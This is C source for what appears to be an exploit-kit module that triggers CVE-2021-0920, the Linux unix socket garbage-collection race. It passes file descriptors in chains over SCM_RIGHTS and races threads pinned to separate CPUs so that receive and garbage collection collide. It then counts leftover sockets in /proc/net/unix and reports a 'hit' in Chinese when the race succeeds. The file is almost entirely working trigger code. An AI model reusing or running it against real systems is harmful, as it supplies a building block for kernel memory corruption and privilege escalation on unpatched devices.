#include "kit.h"
#include <pthread.h>
#include <sys/socket.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <fcntl.h>

static int sv[2];
static pthread_mutex_t m_recvmsg = PTHREAD_MUTEX_INITIALIZER;
static pthread_mutex_t m_gc = PTHREAD_MUTEX_INITIALIZER;
static pthread_cond_t c_gc = PTHREAD_COND_INITIALIZER;
static pthread_cond_t c_recvmsg = PTHREAD_COND_INITIALIZER;
static int g_victim = -1;
static int g_fd34[2];
static int g_chains = 100;

static void send_fd(int s, int fd) {
    struct msghdr msg;
    char buf[CMSG_SPACE(sizeof(int))];
    struct iovec io;
    struct cmsghdr *cmsg;
    memset(&msg, 0, sizeof(msg));
    memset(buf, 0, sizeof(buf));
    io.iov_base = (void *)"";
    io.iov_len = 1;
    msg.msg_iov = &io;
    msg.msg_iovlen = 1;
    msg.msg_control = buf;
    msg.msg_controllen = sizeof(buf);
    cmsg = CMSG_FIRSTHDR(&msg);
    cmsg->cmsg_level = SOL_SOCKET;
    cmsg->cmsg_type = SCM_RIGHTS;
    cmsg->cmsg_len = CMSG_LEN(sizeof(int));
    memcpy(CMSG_DATA(cmsg), &fd, sizeof(int));
    msg.msg_controllen = CMSG_SPACE(sizeof(int));
    if (sendmsg(s, &msg, 0) < 0) out_printf("  send_fd fail errno=%d\n", errno);
}

static void pin_cpu(int core) {
    cpu_set_t mask;
    CPU_ZERO(&mask);
    CPU_SET(core, &mask);
    sched_setaffinity(0, sizeof(mask), &mask);
}

static int unix_count(void) {
    int fd = open("/proc/net/unix", O_RDONLY);
    if (fd < 0) return -1;
    char buf[4096];
    int lines = 0;
    ssize_t n;
    while ((n = read(fd, buf, sizeof(buf))) > 0) {
        for (ssize_t i = 0; i < n; i++) if (buf[i] == '\n') lines++;
    }
    close(fd);
    return lines;
}

static void probe_fd(int fd) {
    struct stat st;
    int domain = -1;
    socklen_t l = sizeof(domain);
    memset(&st, 0, sizeof(st));
    int fr = fstat(fd, &st);
    int gr = getsockopt(fd, SOL_SOCKET, SO_DOMAIN, &domain, &l);
    out_printf("  FD[%d] fstat=%d errno=%d mode=%o size=%lld getsockopt=%d domain=%d\n",
               fd, fr, fr ? errno : 0, (unsigned)(st.st_mode), (long long)st.st_size, gr, domain);
}

static void *t_gc(void *a) {
    (void)a;
    setpriority(PRIO_PROCESS, 0, -19);
    pin_cpu(3);
    pthread_mutex_lock(&m_gc);
    pthread_cond_wait(&c_gc, &m_gc);
    pthread_mutex_unlock(&m_gc);
    int fd = socket(AF_LOCAL, SOCK_STREAM, 0);
    int v3 = socket(AF_LOCAL, SOCK_STREAM, 0);
    close(fd);
    pthread_cond_signal(&c_recvmsg);
    close(v3);
    usleep(0x186A0);
    return NULL;
}

static void *t_setup(void *a) {
    (void)a;
    int *v5 = calloc(2048, sizeof(int));
    if (!v5) return NULL;
    setpriority(PRIO_PROCESS, 0, 19);
    int fd = socket(AF_LOCAL, SOCK_STREAM, 0);
    close(fd);
    usleep(0x61A80);
    socketpair(AF_LOCAL, SOCK_STREAM, 0, g_fd34);
    send_fd(sv[0], g_fd34[1]);
    send_fd(g_fd34[0], g_fd34[0]);
    for (int i = 0; i < g_chains; ++i) {
        socketpair(AF_LOCAL, SOCK_STREAM, 0, &v5[2 * i + 510]);
        for (int k = 0; k < 5; ++k) v5[5 * i + 10 + k] = socket(AF_LOCAL, SOCK_STREAM, 0);
    }
    for (int i = 0; i < g_chains; ++i) {
        send_fd(g_fd34[1], v5[2 * i + 511]);
        for (int k = 0; k < 5; ++k) {
            send_fd(v5[2 * i + 510], v5[5 * i + 10 + k]);
            close(v5[5 * i + 10 + k]);
        }
        close(v5[2 * i + 511]);
        close(v5[2 * i + 510]);
    }
    close(g_fd34[1]);
    close(g_fd34[0]);
    usleep(0x186A0);
    pthread_cond_signal(&c_gc);
    usleep(0x186A0);
    close(sv[0]);
    free(v5);
    return NULL;
}

static void *t_recv(void *a) {
    (void)a;
    char v9 = 0;
    long v10[130];
    struct msghdr v11;
    long received[10];
    int fd;
    int *rptr;
    int v16;
    memset(&v11, 0, sizeof(v11));
    memset(v10, 0, sizeof(v10));
    v10[0] = (long)&v9;
    v10[1] = 1;
    v11.msg_iov = (struct iovec *)&v10;
    v11.msg_iovlen = 1;
    v11.msg_control = received;
    v11.msg_controllen = 20;
    rptr = (int *)received;
    received[0] = 20;
    pin_cpu(2);
    pthread_mutex_lock(&m_recvmsg);
    pthread_cond_wait(&c_recvmsg, &m_recvmsg);
    pthread_mutex_unlock(&m_recvmsg);
    usleep(0xFA);
    int r0 = recvmsg(sv[1], &v11, 0x80042);
    fd = rptr[4];
    out_printf("  recv1=%d fd=%d\n", r0, fd);
    if (fd > 0) recvmsg(fd, &v11, 0x80042);
    g_victim = fd;
    usleep(0x3E8);
    if (fd > 0) recvmsg(fd, &v11, 0x80040);
    v16 = rptr[4];
    usleep(0x186A0);
    if (fd > 0) close(fd);
    if (v16 > 0) close(v16);
    if (sv[1] > 0) close(sv[1]);
    return NULL;
}

static int round_once(void) {
    pthread_t a, b, c;
    g_victim = -1;
    sv[0] = -1;
    sv[1] = -1;
    if (socketpair(AF_LOCAL, SOCK_STREAM, 0, sv) != 0) return -1;
    pthread_create(&b, NULL, t_recv, NULL);
    pthread_create(&a, NULL, t_gc, NULL);
    usleep(0x2710);
    pthread_create(&c, NULL, t_setup, NULL);
    pthread_join(c, NULL);
    pthread_join(b, NULL);
    pthread_join(a, NULL);
    usleep(10);
    if (sv[0] > 0) close(sv[0]);
    if (sv[1] > 0) close(sv[1]);
    return 0;
}

static int gc_body(int argc, char **argv) {
    int rounds = 1;
    if (argc > 1) rounds = atoi(argv[1]);
    if (rounds <= 0) rounds = 1;
    if (argc > 2) g_chains = atoi(argv[2]);
    if (g_chains <= 0) g_chains = 1;
    if (g_chains > 100) g_chains = 100;
    char env[256];
    env_line(env, sizeof(env));
    out_printf("=== CVE-2021-0920 unix_gc 触发 rounds=%d chains=%d ===\n%s\n", rounds, g_chains, env);
    int base = unix_count();
    out_printf("  baseline unix sockets=%d\n", base);
    int leaked_rounds = 0;
    for (int i = 0; i < rounds; i++) {
        int r = round_once();
        out_printf("  round=%d ret=%d victim=%d\n", i, r, g_victim);
        if (g_victim > 0) probe_fd(g_victim);
        usleep(300000);
        int now = unix_count();
        int d = (base > 0 && now > 0) ? now - base : -1;
        out_printf("  after round=%d unix sockets=%d delta=%d\n", i, now, d);
        if (d > 2) { leaked_rounds++; out_printf("  !!! 命中：关闭后 socket 仍残留 %d 个（引用计数没归零）\n", d); }
    }
    out_printf("完成 rounds=%d 泄漏轮=%d 进程仍存活\n", rounds, leaked_rounds);
    return 0;
}

int cmd_gc(int argc, char **argv) {
    return out_run_isolated(gc_body, argv ? argc : 0, argv, "gc");
}
